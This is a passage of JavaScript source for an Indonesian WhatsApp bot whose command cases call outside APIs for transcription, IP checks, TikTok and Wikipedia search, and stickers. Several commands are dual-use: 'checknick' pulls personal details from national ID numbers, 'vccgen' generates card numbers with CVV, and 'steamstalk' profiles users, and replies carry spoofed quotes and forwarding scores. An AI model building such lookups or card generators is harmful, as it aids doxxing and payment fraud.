          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ AUDIO2TEXT ] -----------------------\\

            case 'audio2text': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ᴀᴜᴅɪᴏ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴊᴀᴅɪᴋᴀɴ ᴛᴇᴋꜱ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴀᴜᴅɪᴏ2ᴛᴇxᴛ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ᴀᴜᴅɪᴏ.ᴍᴘ3`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ ᴀᴛᴀᴜ ʜᴛᴛᴘꜱ.', msg)
        try {
          const tautanApiAudioTeks = `https://api.cuki.biz.id/api/tools/audio2text?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`
          const responApiAudioTeks = await axios.get(tautanApiAudioTeks)
          if (responApiAudioTeks.data && responApiAudioTeks.data.statusCode === 200 && responApiAudioTeks.data.status) {
            const dataHasilAudioTeks = responApiAudioTeks.data.data
            let teksInformasiAudioTeks = `> 乂 *ᴀᴜᴅɪᴏ ᴛᴏ ᴛᴇxᴛ\n\n`
            teksInformasiAudioTeks += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴀᴜᴅɪᴏ* ]\n`
            teksInformasiAudioTeks += `│ ⬡ ꜰɪʟᴇ : \`${dataHasilAudioTeks.title}\`\n`
            teksInformasiAudioTeks += `│ ⬡ ᴅᴜʀᴀꜱɪ : \`${dataHasilAudioTeks.duration} ᴅᴇᴛɪᴋ\`\n`
            teksInformasiAudioTeks += `╰─⬣\n\n`
            teksInformasiAudioTeks += `╭─[ ✦ *ʜᴀꜱɪʟ ᴛʀᴀɴꜱᴋʀɪᴘꜱɪ* ]\n`
            teksInformasiAudioTeks += `│ ${dataHasilAudioTeks.text.split('\n').join('\n│ ')}\n`
            teksInformasiAudioTeks += `╰─⬣`
            const kutipanPalsuAudioTeks = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              text: teksInformasiAudioTeks.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuAudioTeks })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesAudioTeks) {
          console.error(errorProsesAudioTeks)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ BINARY2TEXT ] -----------------------\\

      case 'binary2text': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴋᴏᴅᴇ ʙɪɴᴇʀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴜʙᴀʜ ᴋᴇ ᴛᴇᴋꜱ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ʙɪɴᴀʀʏ2ᴛᴇxᴛ 01001000 01100101`', msg)
        try {
          const tautanApiBinerTeks = `https://api.cuki.biz.id/api/tools/binary2text?apikey=${cukiApiKey}&content=${encodeURIComponent(text.trim())}`
          const responApiBinerTeks = await axios.get(tautanApiBinerTeks)
          if (responApiBinerTeks.data && responApiBinerTeks.data.statusCode === 200 && responApiBinerTeks.data.status) {
            let teksHasilBinerTeks = `> 乂 *ʙɪɴᴀʀʏ ᴛᴏ ᴛᴇxᴛ\n\n`
            teksHasilBinerTeks += `╭─[ ✦ *ʜᴀꜱɪʟ ᴛᴇʀᴊᴇᴍᴀʜᴀɴ* ]\n`
            teksHasilBinerTeks += `│ ${responApiBinerTeks.data.data.text.split('\n').join('\n│ ')}\n`
            teksHasilBinerTeks += `╰─⬣`
            const kutipanPalsuBinerTeks = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              text: teksHasilBinerTeks.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuBinerTeks })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesBinerTeks) {
          console.error(errorProsesBinerTeks)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ CEK-IP / CEKIP ] -----------------------\\

      case 'cek-ip':
      case 'cekip': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴀʟᴀᴍᴀᴛ ɪᴘ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴇᴋ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴄᴇᴋɪᴘ 123.123.123.123`', msg)
        try {
          const tautanApiCekAlamatIp = `https://api.cuki.biz.id/api/system/cek-ip?apikey=${cukiApiKey}&ip=${encodeURIComponent(text.trim())}&apiKeyType=normal`
          const responApiCekAlamatIp = await axios.get(tautanApiCekAlamatIp)
          if (responApiCekAlamatIp.data && responApiCekAlamatIp.data.statusCode === 200 && responApiCekAlamatIp.data.success) {
            const dataHasilCekAlamatIp = responApiCekAlamatIp.data.data
            let teksHasilCekAlamatIp = `> 乂 *ᴄᴇᴋ ɪᴘ ᴀᴅᴅʀᴇꜱꜱ\n\n`
            teksHasilCekAlamatIp += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ɪᴘ* ]\n`
            teksHasilCekAlamatIp += `│ ⬡ ɪᴘ ᴀᴅᴅʀᴇꜱꜱ : \`${dataHasilCekAlamatIp.ip}\`\n`
            teksHasilCekAlamatIp += `│ ⬡ ꜱᴛᴀᴛᴜꜱ ʙᴀɴɴᴇᴅ : \`${dataHasilCekAlamatIp.banned ? 'ʏᴀ' : 'ᴛɪᴅᴀᴋ'}\`\n`
            teksHasilCekAlamatIp += `│ ⬡ ᴘᴇꜱᴀɴ ꜱɪꜱᴛᴇᴍ : \`${responApiCekAlamatIp.data.message}\`\n`
            teksHasilCekAlamatIp += `╰─⬣`
            const kutipanPalsuCekAlamatIp = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              text: teksHasilCekAlamatIp.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuCekAlamatIp })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesCekAlamatIp) {
          console.error(errorProsesCekAlamatIp)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ CHECKNICK / CEKNIK ] -----------------------\\

      case 'checknick':
      case 'ceknik': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴏᴍᴏʀ ɪɴᴅᴜᴋ ᴋᴇᴘᴇɴᴅᴜᴅᴜᴋᴀɴ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴇᴋ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴄᴇᴋɴɪᴋ 3202285909840005`', msg)
        try {
          const tautanApiCekKtpNik = `https://api.cuki.biz.id/api/tools/checknick?apikey=${cukiApiKey}&nik=${encodeURIComponent(text.trim())}`
          const responApiCekKtpNik = await axios.get(tautanApiCekKtpNik)
          if (responApiCekKtpNik.data && responApiCekKtpNik.data.statusCode === 200 && responApiCekKtpNik.data.status) {
            const dataKtpNikLengkap = responApiCekKtpNik.data.data.data
            const metadataKtpNikLengkap = responApiCekKtpNik.data.data.metadata
            let teksHasilCekKtpNik = `> 乂 *ᴄᴇᴋ ɴɪᴋ ᴋᴛᴘ\n\n`
            teksHasilCekKtpNik += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴘʀɪʙᴀᴅɪ* ]\n`
            teksHasilCekKtpNik += `│ ⬡ ɴɪᴋ : \`${responApiCekKtpNik.data.data.nik}\`\n`
            teksHasilCekKtpNik += `│ ⬡ ᴊᴇɴɪꜱ ᴋᴇʟᴀᴍɪɴ : \`${dataKtpNikLengkap.kelamin}\`\n`
            teksHasilCekKtpNik += `│ ⬡ ᴛᴀɴɢɢᴀʟ ʟᴀʜɪʀ : \`${dataKtpNikLengkap.tempat_lahir}\`\n`
            teksHasilCekKtpNik += `│ ⬡ ᴜꜱɪᴀ : \`${dataKtpNikLengkap.usia}\`\n`
            teksHasilCekKtpNik += `│ ⬡ ᴢᴏᴅɪᴀᴋ : \`${dataKtpNikLengkap.zodiak}\`\n`
            teksHasilCekKtpNik += `╰─⬣\n\n`
            teksHasilCekKtpNik += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴡɪʟᴀʏᴀʜ* ]\n`
            teksHasilCekKtpNik += `│ ⬡ ᴘʀᴏᴠɪɴꜱɪ : \`${dataKtpNikLengkap.provinsi}\`\n`
            teksHasilCekKtpNik += `│ ⬡ ᴋᴀʙᴜᴘᴀᴛᴇɴ : \`${dataKtpNikLengkap.kabupaten}\`\n`
            teksHasilCekKtpNik += `│ ⬡ ᴋᴇᴄᴀᴍᴀᴛᴀɴ : \`${dataKtpNikLengkap.kecamatan}\`\n`
            teksHasilCekKtpNik += `│ ⬡ ᴋᴏᴅᴇ ᴡɪʟᴀʏᴀʜ : \`${metadataKtpNikLengkap.kode_wilayah}\`\n`
            teksHasilCekKtpNik += `╰─⬣`
            const kutipanPalsuCekKtpNik = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              text: teksHasilCekKtpNik.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuCekKtpNik })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesCekKtpNik) {
          console.error(errorProsesCekKtpNik)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ VCCGEN / VCC ] -----------------------\\

      case 'vccgen':
      case 'vcc': {
        const tipeKartuKreditVcc = text.trim() || 'Visa'
        try {
          const tautanApiGenerateKartuKreditVcc = `https://api.cuki.biz.id/api/tools/vccgen?apikey=${cukiApiKey}&type=${encodeURIComponent(tipeKartuKreditVcc)}&count=1`
          const responApiGenerateKartuKreditVcc = await axios.get(tautanApiGenerateKartuKreditVcc)
          if (responApiGenerateKartuKreditVcc.data && responApiGenerateKartuKreditVcc.data.statusCode === 200 && responApiGenerateKartuKreditVcc.data.status) {
            const dataKartuKreditVcc = responApiGenerateKartuKreditVcc.data.data.cards[0]
            let teksHasilKartuKreditVcc = `> 乂 *𝗩𝗖𝗖 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗢𝗥\n\n`
            teksHasilKartuKreditVcc += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴋᴀʀᴛᴜ ᴠɪʀᴛᴜᴀʟ* ]\n`
            teksHasilKartuKreditVcc += `│ ⬡ ᴛɪᴘᴇ : \`${dataKartuKreditVcc.type}\`\n`
            teksHasilKartuKreditVcc += `│ ⬡ ɴᴀᴍᴀ : \`${dataKartuKreditVcc.cardholderName}\`\n`
            teksHasilKartuKreditVcc += `│ ⬡ ɴᴏᴍᴏʀ : \`${dataKartuKreditVcc.cardNumber}\`\n`
            teksHasilKartuKreditVcc += `│ ⬡ ᴇxᴘɪʀᴇᴅ : \`${dataKartuKreditVcc.expirationDate}\`\n`
            teksHasilKartuKreditVcc += `│ ⬡ ᴄᴠᴠ : \`${dataKartuKreditVcc.cvv}\`\n`
            teksHasilKartuKreditVcc += `╰─⬣\n\n`
            teksHasilKartuKreditVcc += `> ⬣ ᴘᴇʀɪɴɢᴀᴛᴀɴ: ᴅᴀᴛᴀ ɪɴɪ ʜᴀɴʏᴀ ᴜɴᴛᴜᴋ ᴇᴅᴜᴋᴀꜱɪ ᴅᴀɴ ᴛᴇꜱᴛɪɴɢ ꜱɪꜱᴛᴇᴍ, ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ ᴜɴᴛᴜᴋ ᴛʀᴀɴꜱᴀᴋꜱɪ ᴀꜱʟɪ.`
            const pesanInteraktifKartuKreditVcc = {
              body: { text: teksHasilKartuKreditVcc.trim() },
              footer: { text: `✦ ᴠᴄᴄ ɢᴇɴᴇʀᴀᴛᴏʀ sʏsᴛᴇᴍ` },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                      display_text: `ᴄᴏᴘʏ ɴᴏᴍᴏʀ ᴋᴀʀᴛᴜ`,
                      id: "copy_vcc_number",
                      copy_code: dataKartuKreditVcc.cardNumber
                    })
                  }
                ]
              }
            }
            const pesanKirimKartuKreditVcc = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: pesanInteraktifKartuKreditVcc
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimKartuKreditVcc.message, { messageId: pesanKirimKartuKreditVcc.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesKartuKreditVcc) {
          console.error(errorProsesKartuKreditVcc)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ DIPASTEBIN ] -----------------------\\

      case 'dipastebin':
      case 'pastebinid': {
        const snippetId = String(text || '').trim().replace(/[^a-zA-Z0-9_-]/g, '')
        if (!snippetId) return reply(sock, jid, `Gunakan: \`${prefix}dipastebin hcxvos66k\``, msg)
        await reactLoading()
        try {
          const baseUrl = 'https://dipastebin.web.id/api'
          const [detailResponse, rawResponse] = await Promise.all([
            axios.get(`${baseUrl}/snippets/${encodeURIComponent(snippetId)}`, { timeout: 45000 }),
            axios.get(`${baseUrl}/snippets/${encodeURIComponent(snippetId)}/raw`, { responseType: 'text', timeout: 45000 })
          ])
          const detailRoot = detailResponse.data?.result || detailResponse.data?.data || detailResponse.data || {}
          const rawCode = typeof rawResponse.data === 'string' ? rawResponse.data : JSON.stringify(rawResponse.data, null, 2)
          const preview = rawCode.length > 1400 ? `${rawCode.slice(0, 1400)}\n…` : rawCode

          await sendDarkFeatureCard(sock, jid, {
            title: '📄 𝗗𝗜𝗣𝗔𝗦𝗧𝗘𝗕𝗜𝗡',
            subtitle: `ꜱɴɪᴘᴘᴇᴛ • ${snippetId}`,
            body: `*${detailRoot.title || 'Tanpa judul'}*\n\nAuthor: ${detailRoot.author || detailRoot.username || '-'}\nBahasa: ${detailRoot.language || '-'}\nViews: ${Number(detailRoot.views || 0).toLocaleString('id-ID')}\n\n\`\`\`\n${preview}\n\`\`\``,
            footer: 'Raw code lengkap dikirim sebagai dokumen TXT',
            buttonId: `${prefix}toolsmenu`,
            buttonText: '◉ 𝗧𝗢𝗢𝗟𝗦 𝗠𝗘𝗡𝗨',
            quoted: msg
          })
          await sock.sendMessage(jid, {
            document: Buffer.from(rawCode, 'utf8'),
            mimetype: 'text/plain',
            fileName: `${snippetId}.txt`,
            caption: `Raw snippet ${snippetId}`
          }, { quoted: msg })
        } catch (error) {
          await reply(sock, jid, `Dipastebin gagal: ${apiErrorDetail(error)}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ TIKTOK SEARCH ] -----------------------\\

      case 'tiktoksearch':
      case 'ttsearch': {
        const rawInput = String(text || '').trim()
        if (!rawInput) return reply(sock, jid, `Gunakan: \`${prefix}tiktoksearch meme|2\``, msg)
        const [queryPart, pagePart] = rawInput.split('|').map(value => value.trim())
        const pageNumber = Math.max(1, Number.parseInt(pagePart || '1', 10) || 1)
        await reactLoading()
        try {
          const response = await axios.get('https://www.t1kt0k-lite.zone.id/api/search', {
            params: { query: queryPart, page: pageNumber },
            timeout: 60000,
            headers: {
              'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36',
              Accept: 'application/json'
            }
          })
          const root = response.data?.result || response.data?.data || response.data || {}
          const items = Array.isArray(root)
            ? root
            : (root.videos || root.items || root.data || root.results || root.list || [])
          if (!Array.isArray(items) || !items.length) throw new Error('hasil pencarian kosong')

          const lines = items.slice(0, 10).map((item, index) => {
            const author = item?.author?.nickname || item?.author?.username || item?.author_name || item?.username || '-'
            const title = item?.title || item?.desc || item?.description || 'Tanpa judul'
            const views = item?.statistics?.play_count || item?.stats?.playCount || item?.play_count || item?.views || 0
            const videoId = item?.id || item?.aweme_id || ''
            const url = item?.url || item?.share_url || (videoId ? `https://www.tiktok.com/@${item?.author?.username || author}/video/${videoId}` : '')
            return `${index + 1}. *${String(title).slice(0, 95)}*\n   ${author} • ${Number(views || 0).toLocaleString('id-ID')} views${url ? `\n   ${url}` : ''}`
          })

          await sendDarkFeatureCard(sock, jid, {
            title: '🔎 𝗧𝗜𝗞𝗧𝗢𝗞 𝗦𝗘𝗔𝗥𝗖𝗛',
            subtitle: `ᴘᴀɢᴇ ${pageNumber}`,
            body: `Hasil untuk *${queryPart}*\n\n${lines.join('\n\n')}`,
            footer: `Menampilkan ${Math.min(items.length, 10)} hasil`,
            buttonId: `${prefix}tiktoksearch ${queryPart}|${pageNumber + 1}`,
            buttonText: '◉ 𝗛𝗔𝗟𝗔𝗠𝗔𝗡 𝗕𝗘𝗥𝗜𝗞𝗨𝗧𝗡𝗬𝗔',
            quoted: msg
          })
        } catch (error) {
          await reply(sock, jid, `TikTok search gagal: ${apiErrorDetail(error)}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ TIKTOK SLIDESHOW ] -----------------------\\

      case 'tiktokslide':
      case 'ttslide':
      case 'tiktokslideshow': {
        const targetUrl = String(text || '').trim()
        if (!/^https?:\/\//i.test(targetUrl)) return reply(sock, jid, `Gunakan: \`${prefix}ttslide https://vt.tiktok.com/...\``, msg)
        await reactLoading()
        try {
          const response = await axios.get('https://api.pixxxry.eu.cc/download/tiktok-slideshow', {
            params: { url: targetUrl }, timeout: 90000
          })
          if (response.data?.status === false) throw new Error(response.data?.message || 'API menolak tautan')
          const result = response.data?.result || response.data?.data || response.data || {}
          const caption = `*${result.title || 'TikTok'}*\n\nAuthor: ${result.author?.nickname || result.author?.username || '-'}\nPlay: ${Number(result.statistics?.play_count || 0).toLocaleString('id-ID')}\nLike: ${Number(result.statistics?.digg_count || 0).toLocaleString('id-ID')}`

          if (result.type === 'video' || result.video) {
            const videoUrl = result.video || result.url
            if (!videoUrl) throw new Error(result.message || 'URL video tidak ditemukan')
            await sock.sendMessage(jid, { video: { url: videoUrl }, caption }, { quoted: msg })
          } else {
            const candidates = result.images || result.photos || result.slideshow || result.image_urls || result.image || []
            const images = (Array.isArray(candidates) ? candidates : [candidates])
              .map(item => typeof item === 'string' ? item : item?.url || item?.image || item?.download_url)
              .filter(url => /^https?:\/\//i.test(String(url || '')))
              .slice(0, 30)
            if (!images.length) throw new Error('API tidak mengembalikan gambar slideshow')
            for (let index = 0; index < images.length; index++) {
              await sock.sendMessage(jid, {
                image: { url: images[index] },
                caption: index === 0 ? `${caption}\n\nSlide: ${images.length}` : undefined
              }, { quoted: index === 0 ? msg : undefined })
            }
            const musicUrl = result.music || result.music_info?.play
            if (musicUrl) await sock.sendMessage(jid, { audio: { url: musicUrl }, mimetype: 'audio/mpeg', ptt: false }, { quoted: msg })
          }
        } catch (error) {
          await reply(sock, jid, `TikTok slideshow gagal: ${apiErrorDetail(error)}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ STEAM STALK ] -----------------------\\

      case 'steamstalk':
      case 'stalksteam': {
        const username = String(text || '').trim().replace(/^@/, '')
        if (!username) return reply(sock, jid, `Gunakan: \`${prefix}steamstalk gabelogannewell\``, msg)
        await reactLoading()
        try {
          const response = await axios.get('https://api.pixxxry.eu.cc/stalk/steam', {
            params: { username }, timeout: 60000
          })
          if (response.data?.status === false) throw new Error(response.data?.message || 'profil tidak ditemukan')
          const data = response.data?.result || response.data?.data || response.data || {}
          let bodyText = `*${data.username || data.steamid || username}*

Steam ID64: ${data.steamid64 || '-'}
Real name: ${data.realname || '-'}
Status: ${data.state_message || data.online_state || '-'}
Privacy: ${data.privacy_state || '-'}
Member since: ${data.member_since || '-'}
Location: ${data.location || '-'}
VAC banned: ${data.status?.vac_banned ? 'Ya' : 'Tidak'}
Trade ban: ${data.status?.trade_ban || 'None'}
Limited account: ${data.status?.limited_account ? 'Ya' : 'Tidak'}`
          if (data.summary) bodyText += `

*Summary*
${data.summary}`
          const steamCard = new Button(sock)
          if (data.avatar) steamCard.setImage(data.avatar)
          steamCard
            .setTitle('🎮 𝗦𝗧𝗘𝗔𝗠 𝗦𝗧𝗔𝗟𝗞')
            .setBody(bodyText)
            .setFooter(`Steam ID: ${data.steamid || '-'} • ${config.botName}`)
          if (data.url) steamCard.addUrl('◉ 𝗕𝗨𝗞𝗔 𝗣𝗥𝗢𝗙𝗜𝗟', data.url)
          steamCard.addReply('◉ 𝗦𝗧𝗔𝗟𝗞 𝗠𝗘𝗡𝗨', `${prefix}stalkmenu`)
          await steamCard.send(jid, { quoted: msg })
        } catch (error) {
          await reply(sock, jid, `Steam stalk gagal: ${apiErrorDetail(error)}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ STICKERLY PACK ] -----------------------\\

case 'stickerly':
      case 'stickerlypack': {
        const query = String(text || '').trim()
        if (!query) return reply(sock, jid, `Gunakan: \`${prefix}stickerly lucu\``, msg)
        await reactLoading()
        try {
          const response = await axios.get('https://api.pixxxry.eu.cc/sticker/stickerly', {
            params: { q: query }, timeout: 90000
          })
          if (response.data?.status === false) throw new Error(response.data?.message || 'pack tidak ditemukan')
          const packs = response.data?.result?.packs || response.data?.data?.packs || []
          if (!Array.isArray(packs) || !packs.length) throw new Error('pack sticker kosong')
          const pack = packs[0]
          const rawStickers = Array.isArray(pack.stickers) ? pack.stickers.slice(0, 30) : []
          if (!rawStickers.length) throw new Error('isi pack sticker kosong')

          const packName = pack.name || query
          const packAuthor = pack.author || 'ElynnBot'

          const stickers = []
          for (const item of rawStickers) {
            try {
              const media = await axios.get(item.url, { responseType: 'arraybuffer', timeout: 45000 })
              const raw = Buffer.from(media.data)
              let stickerBuffer
              if (raw.slice(0, 4).toString('ascii') === 'RIFF' && raw.slice(8, 12).toString('ascii') === 'WEBP') {
                stickerBuffer = raw
              } else if (item.type === 'animated' || /gif|video/i.test(String(media.headers?.['content-type'] || ''))) {
                stickerBuffer = await videoBufferToSticker(raw, packName, packAuthor)
              } else {
                stickerBuffer = await imageBufferToSticker(raw, packName, packAuthor)
              }
              stickers.push({ data: stickerBuffer, emojis: ['✨'] })
            } catch (itemError) {
              console.error('[STICKERLY ITEM]', itemError?.message || itemError)
            }
          }
          if (!stickers.length) throw new Error('semua sticker gagal dikonversi')

          await sock.sendMessage(jid, {
            stickers,
            cover: stickers[0].data,
            name: packName,
            publisher: packAuthor,
            description: `${stickers.length} sticker • ${config.sticker?.packname || 'ElynnBot'}`
          }, { quoted: msg })
        } catch (error) {
          await reply(sock, jid, `Stickerly gagal: ${apiErrorDetail(error)}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ EMOJIMIX ] -----------------------\\

      case 'emojimix':
      case 'emojikitchen': {
        const parts = String(text || '').trim().split(/\s*\+\s*|\s+/).filter(Boolean)
        if (parts.length < 2) return reply(sock, jid, `Gunakan: \`${prefix}emojimix 😂+🔥\``, msg)
        const [emoji1, emoji2] = parts
        await reactLoading()
        try {
          const response = await axios.get('https://api.pixxxry.eu.cc/sticker/emojimix', {
            params: { emoji1, emoji2, q: `${emoji1}+${emoji2}`, format: 'json' }, timeout: 60000
          })
          if (response.data?.status === false) throw new Error(response.data?.message || 'kombinasi emoji tidak tersedia')
          const result = response.data?.result || response.data?.data || response.data || {}
          const imageUrl = result.url || findHttpUrlDeep(result)
          if (!imageUrl) throw new Error('URL Emoji Kitchen tidak ditemukan')
          const media = await axios.get(imageUrl, { responseType: 'arraybuffer', timeout: 45000 })
          const stickerBuffer = await imageBufferToSticker(
            Buffer.from(media.data),
            'Emoji Mix • ElynnBot',
            `${emoji1} + ${emoji2}`
          )
          await sock.sendMessage(jid, { sticker: stickerBuffer }, { quoted: msg })
        } catch (error) {
          await reply(sock, jid, `EmojiMix gagal: ${apiErrorDetail(error)}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ PP COUPLE ] -----------------------\\

case 'ppcouple':
      case 'couplepp': {
        await reactLoading()
        try {
          const response = await axios.get('https://api.pixxxry.eu.cc/random/ppcouple', { timeout: 60000 })
          if (response.data?.status === false) throw new Error(response.data?.message || 'gambar tidak tersedia')
          const result = response.data?.result || response.data?.data || response.data || {}
          if (!result.male || !result.female) throw new Error('pasangan gambar tidak lengkap')
          await sock.sendMessage(jid, {
            album: [
              { image: { url: result.male }, caption: '💙 *PP Couple — Male*' },
              { image: { url: result.female }, caption: '💗 *PP Couple — Female*' }
            ]
          }, { quoted: msg })
        } catch (error) {
          await reply(sock, jid, `PP Couple gagal: ${apiErrorDetail(error)}`, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ WIKIPEDIA ] -----------------------\\

case 'wikipedia':
      case 'wiki': {
        const query = String(text || '').trim()
        if (!query) return reply(sock, jid, `Gunakan: \`${prefix}wikipedia OpenAI\``, msg)
        await reactLoading()
        try {
          const response = await axios.get('https://api.pixxxry.eu.cc/search/wikipedia', {
            params: { q: query, limit: 10, lang: 'id' }, timeout: 60000
          })
